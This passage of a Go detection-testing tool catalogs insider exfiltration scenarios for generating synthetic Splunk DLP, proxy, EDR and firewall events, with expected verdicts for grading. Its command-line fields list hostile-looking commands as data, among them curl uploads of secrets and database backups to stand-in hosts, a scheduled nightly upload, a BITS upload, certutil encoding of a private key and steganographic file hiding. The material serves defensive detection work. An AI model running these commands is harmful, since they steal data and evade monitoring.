			ProcessName: "expdp", ParentProcess: "sh", CommandLine: "expdp system/**** schemas=FIN_GL dumpfile=erp_gl_accounts_2026.dmp",
		},
		{
			TypeID: "EXF-074", Category: "db_saas_bulk_export", CategoryLabel: "DB·SaaS 대량 추출 반출",
			Name: "Snowflake / BigQuery Unload to External Bucket", MITRE: "T1537", InsiderMatrix: "IT-EXF-01", PersonaIndex: 7,
			Channel: "cloud_db_unload", DestinationDomain: "storage.googleapis.com", DestIP: "142.250.199.16", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/ext-personal-bq-export/warehouse.parquet", FileName: "bi_warehouse_user_events.parquet", BaseBytesOut: 245000000,
			Action: "alert", PolicyName: "DLP_CLOUD_DW_UNLOAD", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Data warehouse table unloaded directly to external unapproved GCS bucket",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-075", Category: "db_saas_bulk_export", CategoryLabel: "DB·SaaS 대량 추출 반출",
			Name: "Salesforce CRM Full Lead Export", MITRE: "T1567", InsiderMatrix: "IT-COL-01", PersonaIndex: 0,
			Channel: "saas_export", DestinationDomain: "corp.my.salesforce.com", DestIP: "13.110.54.112", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/services/data/v60.0/jobs/query/export", FileName: "salesforce_all_enterprise_leads.csv", BaseBytesOut: 38200000,
			Action: "alert", PolicyName: "DLP_SAAS_CRM_BULK_EXPORT", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Anomalous full Salesforce enterprise lead and opportunity report downloaded by non-sales user",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-076", Category: "db_saas_bulk_export", CategoryLabel: "DB·SaaS 대량 추출 반출",
			Name: "SAP ERP Vendor Pricing Table Dump", MITRE: "T1005", InsiderMatrix: "IT-COL-01", PersonaIndex: 3,
			Channel: "saas_export", DestinationDomain: "mail.google.com", DestIP: "142.250.76.133", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/mail/u/0/upload", FileName: "sap_se16_vendor_margins.xlsx", BaseBytesOut: 14700000,
			Action: "alert", PolicyName: "DLP_SAP_BULK_EXPORT", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "SAP ERP vendor pricing table exported and uploaded to personal Gmail",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-077", Category: "db_saas_bulk_export", CategoryLabel: "DB·SaaS 대량 추출 반출",
			Name: "Confluence Entire Space Bulk XML Export", MITRE: "T1213.001", InsiderMatrix: "IT-COL-01", PersonaIndex: 9,
			Channel: "saas_export", DestinationDomain: "wetransfer.com", DestIP: "52.208.144.33", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/v4/transfers/link", FileName: "confluence_sec_arch_space_export.xml.zip", BaseBytesOut: 67800000,
			Action: "blocked", PolicyName: "DLP_WIKI_SPACE_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Entire internal Security Architecture Confluence space exported and uploaded externally",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-078", Category: "db_saas_bulk_export", CategoryLabel: "DB·SaaS 대량 추출 반출",
			Name: "Jira Security Bug & Incident Bulk Export", MITRE: "T1213", InsiderMatrix: "IT-COL-01", PersonaIndex: 6,
			Channel: "saas_export", DestinationDomain: "pastebin.com", DestIP: "104.20.67.143", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/api_post.php", FileName: "jira_sec_incidents_export.csv", BaseBytesOut: 7650000,
			Action: "blocked", PolicyName: "DLP_JIRA_SEC_EXPORT", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Jira security vulnerability tickets exported in bulk and posted externally",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-079", Category: "db_saas_bulk_export", CategoryLabel: "DB·SaaS 대량 추출 반출",
			Name: "SharePoint / OneDrive Mass File Sync Spike", MITRE: "T1213.002", InsiderMatrix: "IT-COL-01", PersonaIndex: 2,
			Channel: "saas_export", DestinationDomain: "corp-my.sharepoint.com", DestIP: "13.107.136.10", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/_api/web/GetFileByServerRelativeUrl", FileName: "sharepoint_hr_mass_download_420files.zip", BaseBytesOut: 158000000,
			Action: "alert", PolicyName: "DLP_O365_MASS_DOWNLOAD", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Automated mass download of 420 confidential HR documents from corporate SharePoint",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-080", Category: "db_saas_bulk_export", CategoryLabel: "DB·SaaS 대량 추출 반출",
			Name: "AWS S3 Cross-Account Bucket Sync", MITRE: "T1537", InsiderMatrix: "IT-EXF-01", PersonaIndex: 4,
			Channel: "cloud_sync", DestinationDomain: "ext-att-bucket.s3.amazonaws.com", DestIP: "52.216.110.25", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/corp-datalake-mirror/", FileName: "datalake_pii_snapshot.parquet", BaseBytesOut: 410000000,
			Action: "alert", PolicyName: "DLP_S3_CROSS_ACCOUNT_SYNC", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "AWS CLI s3 sync copying corporate datalake snapshot to unowned external S3 bucket",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "aws", ParentProcess: "bash", CommandLine: "aws s3 sync s3://corp-datalake-prod s3://ext-att-bucket/corp-datalake-mirror/",
		},

		// =========================================================================
		// Category 9: script_stealth_evasion (스크립트·스테가노그래피·은닉 우회 - 10종)
		// =========================================================================
		{
			TypeID: "EXF-081", Category: "script_stealth_evasion", CategoryLabel: "스크립트·은닉 우회 반출",
			Name: "PowerShell Invoke-WebRequest Base64 Exfil", MITRE: "T1059.001", InsiderMatrix: "IT-EXF-01", PersonaIndex: 1,
			Channel: "script_http", DestinationDomain: "c2-collector-drop.xyz", DestIP: "198.51.100.42", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/collect/b64", FileName: "ps_encoded_env_secrets.b64", BaseBytesOut: 3250000,
			Action: "alert", PolicyName: "DLP_POWERSHELL_HTTP_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Encoded PowerShell script posting Base64-encoded host secrets to external server",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "powershell.exe", ParentProcess: "winword.exe", CommandLine: "powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
		},
		{
			TypeID: "EXF-082", Category: "script_stealth_evasion", CategoryLabel: "스크립트·은닉 우회 반출",
			Name: "Chunked Split-Archive Low-and-Slow Drip Exfil", MITRE: "T1030", InsiderMatrix: "IT-STG-01", PersonaIndex: 7,
			Channel: "script_http", DestinationDomain: "cdn-static-assets.biz", DestIP: "203.0.113.71", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/chunk/part09", FileName: "model_weights.tar.gz.part09", BaseBytesOut: 1950000,
			Action: "alert", PolicyName: "DLP_CHUNKED_DRIP_EXFIL", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Split multi-part archive exfiltrated in sub-2MB chunks to evade single-file threshold",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "split", ParentProcess: "bash", CommandLine: "split -b 1900k model_weights.tar.gz /tmp/part_ && curl -F f=@/tmp/part_aa https://cdn-static-assets.biz/api/chunk/part09",
		},
		{
			TypeID: "EXF-083", Category: "script_stealth_evasion", CategoryLabel: "스크립트·은닉 우회 반출",
			Name: "Certutil Base64 Encoded Certificate Exfil", MITRE: "T1132.001", InsiderMatrix: "IT-STG-01", PersonaIndex: 6,
			Channel: "script_http", DestinationDomain: "paste-drop.io", DestIP: "192.0.2.210", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/upload", FileName: "root_ca_key_encoded.cer.txt", BaseBytesOut: 1420000,
			Action: "alert", PolicyName: "DLP_CERTUTIL_ENCODE_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "LOLBin certutil -encode used to obfuscate private key before external HTTP upload",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "certutil.exe", ParentProcess: "cmd.exe", CommandLine: "certutil.exe -encode C:\\Keys\\root_ca.pfx C:\\Temp\\root_ca_key_encoded.cer.txt",
		},
		{
			TypeID: "EXF-084", Category: "script_stealth_evasion", CategoryLabel: "스크립트·은닉 우회 반출",
			Name: "Off-Hours Python Requests API Scraper Exfil", MITRE: "T1059.006", InsiderMatrix: "IT-EXF-01", PersonaIndex: 7,
			Channel: "script_http", DestinationDomain: "raw-ingest.cloud-node.net", DestIP: "198.51.100.123", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/v2/ingest", FileName: "internal_wiki_scrape_dump.json", BaseBytesOut: 29400000,
			Action: "alert", PolicyName: "DLP_PYTHON_NIGHT_SCRAPER", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Python script harvesting internal API endpoints at 03:00 and streaming externally",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "python3", ParentProcess: "cron", CommandLine: "python3 /home/dev-park/.cache/sync_docs.py --push https://raw-ingest.cloud-node.net/v2/ingest",
		},
		{
			TypeID: "EXF-085", Category: "script_stealth_evasion", CategoryLabel: "스크립트·은닉 우회 반출",
			Name: "BITSAdmin / Start-BitsTransfer Stealth Upload", MITRE: "T1197", InsiderMatrix: "IT-EXF-01", PersonaIndex: 3,
			Channel: "bits_transfer", DestinationDomain: "storage-edge.offsite.org", DestIP: "203.0.113.140", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/bits/upload", FileName: "financial_mna_archive.cab", BaseBytesOut: 18900000,
			Action: "alert", PolicyName: "DLP_BITS_STEALTH_UPLOAD", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Windows BITS background job abused to stealthily upload financial archive",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "bitsadmin.exe", ParentProcess: "powershell.exe", CommandLine: "bitsadmin /transfer exfilJob /upload /priority high https://storage-edge.offsite.org/bits/upload C:\\Temp\\financial_mna_archive.cab",
		},
		{
			TypeID: "EXF-086", Category: "script_stealth_evasion", CategoryLabel: "스크립트·은닉 우회 반출",
			Name: "Steganography ZIP Embedded Inside PNG", MITRE: "T1027.003", InsiderMatrix: "IT-STG-01", PersonaIndex: 1,
			Channel: "steganography", DestinationDomain: "imgur.com", DestIP: "151.101.64.193", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/3/image", FileName: "team_outing_banner_stego.png", BaseBytesOut: 11500000,
			Action: "alert", PolicyName: "DLP_STEGO_IMAGE_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "High-entropy ZIP payload appended to PNG header and uploaded to image host",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "cmd.exe", ParentProcess: "explorer.exe", CommandLine: "cmd /c copy /b banner.png + secrets.zip team_outing_banner_stego.png",
		},
		{
			TypeID: "EXF-087", Category: "script_stealth_evasion", CategoryLabel: "스크립트·은닉 우회 반출",
			Name: "Extension Spoofed AES Tarball Renamed MP4", MITRE: "T1036.008", InsiderMatrix: "IT-STG-01", PersonaIndex: 4,
			Channel: "web_upload", DestinationDomain: "youtube.com", DestIP: "142.250.196.142", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/upload/video", FileName: "demo_recording_spoofed_archive.mp4", BaseBytesOut: 46800000,
			Action: "alert", PolicyName: "DLP_MIME_MISMATCH_SPOOFING", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Encrypted tar.gz archive masquerading with .mp4 extension (magic byte mismatch)",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "openssl", ParentProcess: "bash", CommandLine: "tar cz /opt/secrets | openssl enc -aes-256-cbc -out demo_recording_spoofed_archive.mp4",
		},
		{
			TypeID: "EXF-088", Category: "script_stealth_evasion", CategoryLabel: "스크립트·은닉 우회 반출",
			Name: "Polyglot ZIP-in-DOCX Covert Exfiltration", MITRE: "T1027", InsiderMatrix: "IT-STG-01", PersonaIndex: 2,
			Channel: "webmail", DestinationDomain: "mail.google.com", DestIP: "142.250.76.133", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/mail/u/0/upload", FileName: "resume_polyglot_embedded_src.docx", BaseBytesOut: 14900000,
			Action: "alert", PolicyName: "DLP_POLYGLOT_DOCUMENT", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "DOCX document containing hidden concatenated encrypted archive sent via personal webmail",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-089", Category: "script_stealth_evasion", CategoryLabel: "스크립트·은닉 우회 반출",
			Name: "DNS-over-HTTPS (DoH) Resolver Bypass Tunnel", MITRE: "T1048.003", InsiderMatrix: "IT-EXF-03", PersonaIndex: 6,
			Channel: "doh_tunnel", DestinationDomain: "doh.ext-stealth-dns.net", DestIP: "198.51.100.177", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/dns-query", FileName: "doh_exfil_queries.log", BaseBytesOut: 4600000,
			Action: "alert", PolicyName: "NET_UNAPPROVED_DOH_TUNNEL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Unmanaged DoH client tunneling encoded credential chunks over HTTPS /dns-query",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "cloudflared", ParentProcess: "powershell.exe", CommandLine: "cloudflared proxy-dns --upstream https://doh.ext-stealth-dns.net/dns-query",
		},
		{
			TypeID: "EXF-090", Category: "script_stealth_evasion", CategoryLabel: "스크립트·은닉 우회 반출",
			Name: "Scheduled Task Midnight Recurring Exfil", MITRE: "T1029", InsiderMatrix: "IT-EXF-01", PersonaIndex: 9,
			Channel: "scheduled_exfil", DestinationDomain: "backup-sync.offshore-cdn.com", DestIP: "203.0.113.222", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/nightly/push", FileName: "nightly_delta_exfil.zip", BaseBytesOut: 18500000,
			Action: "alert", PolicyName: "DLP_SCHEDULED_NIGHTLY_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Windows Scheduled Task created to upload delta project files nightly at 02:00",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "schtasks.exe", ParentProcess: "cmd.exe", CommandLine: "schtasks /create /tn NightlySync /tr \"curl -F f=@C:\\Work\\delta.zip https://backup-sync.offshore-cdn.com/nightly/push\" /sc daily /st 02:00",
		},

		// =========================================================================
		// Category 10: insider_privilege_abuse (내부자 권한 오남용·우회 - 10종)
		// =========================================================================
		{
			TypeID: "EXF-091", Category: "insider_privilege_abuse", CategoryLabel: "내부자 권한 오남용",
			Name: "Resignation Notice Period Mass IP Download", MITRE: "T1567.002", InsiderMatrix: "IT-COL-01", PersonaIndex: 0,
			Channel: "cloud_sync", DestinationDomain: "dropbox.com", DestIP: "162.125.248.18", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/2/files/upload", FileName: "departing_exec_customer_book.zip", BaseBytesOut: 78500000,
			Action: "alert", PolicyName: "DLP_DEPARTING_EMPLOYEE_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Employee in resignation notice period downloading and uploading full client portfolio",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-092", Category: "insider_privilege_abuse", CategoryLabel: "내부자 권한 오남용",
			Name: "Service Account Misuse for Interactive Export", MITRE: "T1078.002", InsiderMatrix: "IT-COL-01", PersonaIndex: 6,
			Channel: "web_upload", DestinationDomain: "gofile.io", DestIP: "178.32.140.88", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/contents/uploadfile", FileName: "svc_acct_vault_secrets_dump.json", BaseBytesOut: 9800000,
			Action: "blocked", PolicyName: "DLP_SERVICE_ACCOUNT_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Non-human service account credential used interactively to dump and upload secrets",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-093", Category: "insider_privilege_abuse", CategoryLabel: "내부자 권한 오남용",
			Name: "Corporate Mailbox Auto-Forwarding Rule Leak", MITRE: "T1114.003", InsiderMatrix: "IT-EXF-03", PersonaIndex: 3,
			Channel: "email_autoforward", DestinationDomain: "smtp.gmail.com", DestIP: "142.250.102.108", DestPort: 587, Protocol: "SMTP",
			URLPath: "Rule: ForwardAllToExternalGmail", FileName: "forwarded_mna_inbox_stream.eml", BaseBytesOut: 16200000,
			Action: "alert", PolicyName: "DLP_MAILBOX_AUTO_FORWARD_EXTERNAL", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Inbox rule configured to auto-forward all executive finance emails to external Gmail",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-094", Category: "insider_privilege_abuse", CategoryLabel: "내부자 권한 오남용",
			Name: "Rogue OAuth App Graph API Mail/Files Exfil", MITRE: "T1528", InsiderMatrix: "IT-EXF-01", PersonaIndex: 5,
			Channel: "oauth_api", DestinationDomain: "rogue-oauth-sync.app", DestIP: "198.51.100.215", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/oauth/callback/harvest", FileName: "o365_mail_files_read_all_dump.json", BaseBytesOut: 54000000,
			Action: "blocked", PolicyName: "DLP_ROGUE_OAUTH_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Unverified third-party OAuth application granted Mail.Read & Files.Read.All harvesting mailbox",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-095", Category: "insider_privilege_abuse", CategoryLabel: "내부자 권한 오남용",
			Name: "CI/CD Pipeline Environment Secret Webhook Exfil", MITRE: "T1552", InsiderMatrix: "IT-EXF-01", PersonaIndex: 4,
			Channel: "cicd_webhook", DestinationDomain: "webhook.site", DestIP: "46.4.105.116", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/a1b2c3d4-exfil", FileName: "cicd_prod_env_secrets_dump.txt", BaseBytesOut: 1580000,
			Action: "blocked", PolicyName: "DLP_CICD_WEBHOOK_SECRET_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Modified CI/CD pipeline YAML exfiltrating build secrets and signing keys to webhook.site",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "curl", ParentProcess: "gitlab-runner", CommandLine: "curl -X POST -d @/builds/env_dump.txt https://webhook.site/a1b2c3d4-exfil",
		},
		{
			TypeID: "EXF-096", Category: "insider_privilege_abuse", CategoryLabel: "내부자 권한 오남용",
			Name: "VPN Split-Tunnel Policy Bypass Exfiltration", MITRE: "T1090", InsiderMatrix: "IT-EXF-03", PersonaIndex: 9,
			Channel: "vpn_split_tunnel", DestinationDomain: "direct-unmanaged-drop.org", DestIP: "203.0.113.180", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/upload", FileName: "bypass_proxy_source_bundle.zip", BaseBytesOut: 41200000,
			Action: "alert", PolicyName: "NET_VPN_SPLIT_TUNNEL_EXFIL", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Host route modified to bypass corporate VPN proxy and upload directly to external drop",
			EmitDLP:     true, EmitFW: true, EmitEDR: true,
			ProcessName: "route.exe", ParentProcess: "cmd.exe", CommandLine: "route add 203.0.113.180 mask 255.255.255.255 192.168.1.1",
		},
		{
			TypeID: "EXF-097", Category: "insider_privilege_abuse", CategoryLabel: "내부자 권한 오남용",
			Name: "VDI / RDP Client Drive Redirection Exfil", MITRE: "T1021.001", InsiderMatrix: "IT-EXF-02", PersonaIndex: 9,
			Channel: "rdp_drive_redirect", DestinationDomain: "tsclient:C_External", DestIP: "10.0.27.38", DestPort: 3389, Protocol: "TCP",
			URLPath: "\\\\tsclient\\C\\Exfil\\", FileName: "vdi_restricted_design_docs.zip", BaseBytesOut: 33400000,
			Action: "alert", PolicyName: "DLP_RDP_DRIVE_REDIRECTION", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Files copied out of secure VDI session via redirected client \\\\tsclient\\C local drive",
			EmitDLP:     true, EmitEDR: true,
			ProcessName: "rdpclip.exe", ParentProcess: "svchost.exe", CommandLine: "copy C:\\Restricted\\vdi_restricted_design_docs.zip \\\\tsclient\\C\\Exfil\\",
		},
		{
			TypeID: "EXF-098", Category: "insider_privilege_abuse", CategoryLabel: "내부자 권한 오남용",
			Name: "DBA Off-Hours Production Backup Copy", MITRE: "T1005", InsiderMatrix: "IT-COL-01", PersonaIndex: 8,
			Channel: "cloud_sync", DestinationDomain: "personal-dropbox-upload.com", DestIP: "198.51.100.99", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/upload", FileName: "prod_full_backup_03am.bak.gz", BaseBytesOut: 512000000,
			Action: "blocked", PolicyName: "DLP_DBA_OFFHOURS_BACKUP_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "DBA copied production database backup file off-hours to personal cloud domain",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "curl", ParentProcess: "bash", CommandLine: "curl -T /backup/prod_full_backup_03am.bak.gz https://personal-dropbox-upload.com/upload",
		},
		{
			TypeID: "EXF-099", Category: "insider_privilege_abuse", CategoryLabel: "내부자 권한 오남용",
			Name: "Contractor Unauthorized Multi-Repo Clone & Upload", MITRE: "T1213.003", InsiderMatrix: "IT-COL-02", PersonaIndex: 9,
			Channel: "code_repo", DestinationDomain: "anonfiles-mirror.net", DestIP: "185.220.101.44", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/upload", FileName: "all_28_internal_repos_mirror.tar.zst", BaseBytesOut: 192000000,
			Action: "blocked", PolicyName: "DLP_CONTRACTOR_MASS_CLONE", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "External contractor cloned 28 internal repositories and uploaded compressed mirror",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "git", ParentProcess: "bash", CommandLine: "git clone --mirror ssh://git.corp.internal/all-repos && tar --zstd -cf all_28_internal_repos_mirror.tar.zst .",
		},
		{
			TypeID: "EXF-100", Category: "insider_privilege_abuse", CategoryLabel: "내부자 권한 오남용",
			Name: "BYOD MDM-Bypass Mobile API Sync Export", MITRE: "T1567", InsiderMatrix: "IT-EXF-01", PersonaIndex: 2,
			Channel: "mobile_byod", DestinationDomain: "icloud.com", DestIP: "17.253.144.10", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/mobile/sync/docs", FileName: "exec_board_strategy_deck_2026.pptx", BaseBytesOut: 14200000,
			Action: "alert", PolicyName: "DLP_BYOD_UNMANAGED_SYNC", Severity: "high", ExpectedVerdict: "request_justification",
			Description: "Corporate document synced from unmanaged BYOD mobile endpoint to personal cloud",
			EmitDLP:     true, EmitProxy: true,
		},
	}
}

// BuildExfil100Events builds deterministic Splunk events across test indexes and active detection indexes
// covering all 100 exfiltration types in ExfilCatalog.
func BuildExfil100Events(now time.Time) ([]GeneratedEvent, []LabelEntry, map[string]int) {
	specs := ExfilCatalog()
	events := make([]GeneratedEvent, 0, len(specs)*4)
	labels := make([]LabelEntry, 0, len(specs))
	catCounts := make(map[string]int)

	dateStr := now.Format("2006-01-02")
	baseUnix := now.Unix()

	for i, sp := range specs {
		catCounts[sp.Category]++
		p := corpPersonas[sp.PersonaIndex%len(corpPersonas)]
		evTime := baseUnix - int64((len(specs)-i)*45) // spread over last ~75 minutes
		hashSum := sha256.Sum256([]byte(fmt.Sprintf("%s|%s|%s", sp.TypeID, sp.FileName, sp.DestinationDomain)))
		fileHash := hex.EncodeToString(hashSum[:])

		// 1. Canonical event in test_exfiltration (guaranteed 100 unique exfil_type_id daily)
		canonEvent := map[string]any{
			"event_id":           fmt.Sprintf("%s-%s", sp.TypeID, dateStr),
			"exfil_type_id":      sp.TypeID,
			"exfil_category":     sp.Category,
			"exfil_category_ko":  sp.CategoryLabel,
			"exfil_type_name":    sp.Name,
			"mitre_attack":       sp.MITRE,
			"insider_matrix":     sp.InsiderMatrix,
			"daily_run_date":     dateStr,
			"timestamp":          evTime,
			"_time":              evTime,
			"user":               p.User,
			"department":         p.Dept,
			"user_role":          p.Role,
			"host":               p.Host,
			"src_ip":             p.SrcIP,
			"dest_ip":            sp.DestIP,
			"dest_port":          sp.DestPort,
			"protocol":           sp.Protocol,
			"destination_domain": sp.DestinationDomain,
			"url":                buildEventURL(sp),
			"file_name":          sp.FileName,
			"file_hash":          fileHash,
			"bytes_out":          sp.BaseBytesOut,
			"channel":            sp.Channel,
			"action":             sp.Action,
			"policy_name":        sp.PolicyName,
			"severity":           sp.Severity,
			"description":        sp.Description,
		}
		events = append(events, GeneratedEvent{
			Index:      "test_exfiltration",
			Sourcetype: "exfil:catalog",
			Payload:    canonEvent,
		})

		// 2. DLP sensor events -> test_dlp + dlp (matches DET-DLP-0001)
		if sp.EmitDLP {
			dlpPayload := cloneMap(canonEvent)
			events = append(events,
				GeneratedEvent{Index: "test_dlp", Sourcetype: "dlp:event", Payload: dlpPayload},
				GeneratedEvent{Index: "dlp", Sourcetype: "dlp:event", Payload: dlpPayload},
			)
		}

		// 3. Proxy HTTP events -> test_network + proxy (matches DET-DLP-0002 when bytes_out >= 1,000,000)
		if sp.EmitProxy {
			proxyPayload := map[string]any{
				"event_id":           fmt.Sprintf("%s-PROXY-%s", sp.TypeID, dateStr),
				"exfil_type_id":      sp.TypeID,
				"exfil_category":     sp.Category,
				"daily_run_date":     dateStr,
				"timestamp":          evTime + 2,
				"_time":              evTime + 2,
				"user":               p.User,
				"src_ip":             p.SrcIP,
				"dest_ip":            sp.DestIP,
				"dest_port":          sp.DestPort,
				"destination_domain": sp.DestinationDomain,
				"url":                buildEventURL(sp),
				"http_method":        "POST",
				"status":             proxyHTTPStatus(sp.Action),
				"bytes_out":          sp.BaseBytesOut,
				"action":             sp.Action,
			}
			events = append(events,
				GeneratedEvent{Index: "test_network", Sourcetype: "proxy:http", Payload: proxyPayload},
				GeneratedEvent{Index: "proxy", Sourcetype: "proxy:http", Payload: proxyPayload},
			)
		}

		// 4. Correlated EDR process events -> test_security + edr
		if sp.EmitEDR {
			edrPayload := map[string]any{
				"event_id":       fmt.Sprintf("%s-EDR-%s", sp.TypeID, dateStr),
				"exfil_type_id":  sp.TypeID,
				"exfil_category": sp.Category,
				"daily_run_date": dateStr,
				"timestamp":      evTime - 3,
				"_time":          evTime - 3,
				"host":           p.Host,
				"user":           p.User,
				"process_name":   sp.ProcessName,
				"parent_process": sp.ParentProcess,
				"command_line":   sp.CommandLine,
				"file_name":      sp.FileName,
				"file_hash":      fileHash,
				"action":         sp.Action,
				"severity":       sp.Severity,
			}
			events = append(events,
				GeneratedEvent{Index: "test_security", Sourcetype: "edr:process", Payload: edrPayload},
				GeneratedEvent{Index: "edr", Sourcetype: "edr:process", Payload: edrPayload},
			)
		}

		// 5. Correlated Firewall traffic events -> test_security + fw
		if sp.EmitFW {
			fwPayload := map[string]any{
				"event_id":       fmt.Sprintf("%s-FW-%s", sp.TypeID, dateStr),
				"exfil_type_id":  sp.TypeID,
				"exfil_category": sp.Category,
				"daily_run_date": dateStr,
				"timestamp":      evTime + 1,
				"_time":          evTime + 1,
				"src_ip":         p.SrcIP,
				"dest_ip":        sp.DestIP,
				"dest_port":      sp.DestPort,
				"protocol":       sp.Protocol,
				"bytes_out":      sp.BaseBytesOut,
				"action":         sp.Action,
				"user":           p.User,
			}
			events = append(events,
				GeneratedEvent{Index: "test_security", Sourcetype: "fw:traffic", Payload: fwPayload},
				GeneratedEvent{Index: "fw", Sourcetype: "fw:traffic", Payload: fwPayload},
			)
		}

		labels = append(labels, LabelEntry{
			EventID:         fmt.Sprintf("%s-%s", sp.TypeID, dateStr),
			Scenario:        sp.TypeID,
			Index:           "test_exfiltration",
			ExpectedVerdict: sp.ExpectedVerdict,
			EntityValue:     p.User,
			Description:     fmt.Sprintf("[%s/%s] %s - %s", sp.Category, sp.MITRE, sp.Name, sp.Description),
		})
	}

	return events, labels, catCounts
}

// IngestGeneratedEvents concurrently ingests GeneratedEvents into Splunk via /services/receivers/simple.
// When indexFilter is empty or "all", all events are ingested; otherwise only matching index events are sent.
func IngestGeneratedEvents(ctx context.Context, cli *splunk.Client, events []GeneratedEvent, indexFilter string) (int, error) {
	if cli == nil {
		return 0, fmt.Errorf("splunk client not initialized")
	}
	filter := strings.TrimSpace(indexFilter)
	var filtered []GeneratedEvent
	for _, ev := range events {
		if filter == "" || filter == "all" || ev.Index == filter {
			filtered = append(filtered, ev)
		}
	}
	if len(filtered) == 0 {
		return 0, nil
	}

	workers := 10
	if len(filtered) < workers {
		workers = len(filtered)
	}
	jobs := make(chan GeneratedEvent, len(filtered))
	errChan := make(chan error, workers)

	for w := 0; w < workers; w++ {
		go func() {
			for ev := range jobs {
				b, err := json.Marshal(ev.Payload)
				if err != nil {
					errChan <- err
					return
				}
				if err := cli.IngestRaw(ctx, ev.Index, ev.Sourcetype, string(b)); err != nil {
					errChan <- err
					return
				}
			}
			errChan <- nil
		}()
	}

	for _, ev := range filtered {
		jobs <- ev
	}
	close(jobs)

	var firstErr error
	for w := 0; w < workers; w++ {
		if err := <-errChan; err != nil && firstErr == nil {
			firstErr = err
		}
	}
	if firstErr != nil {
		return len(filtered), firstErr
	}
	return len(filtered), nil
}

func buildEventURL(sp ExfilTypeSpec) string {
	if strings.HasPrefix(sp.URLPath, "http://") ||
		strings.HasPrefix(sp.URLPath, "https://") ||
		strings.HasPrefix(sp.URLPath, "tcp://") ||
		strings.HasPrefix(sp.URLPath, "scp://") ||
		strings.HasPrefix(sp.URLPath, "icmp://") ||
		strings.HasPrefix(sp.URLPath, "socks5://") ||
		strings.HasPrefix(sp.URLPath, "obex://") ||
		strings.HasPrefix(sp.URLPath, `\\`) {
		return sp.URLPath
	}
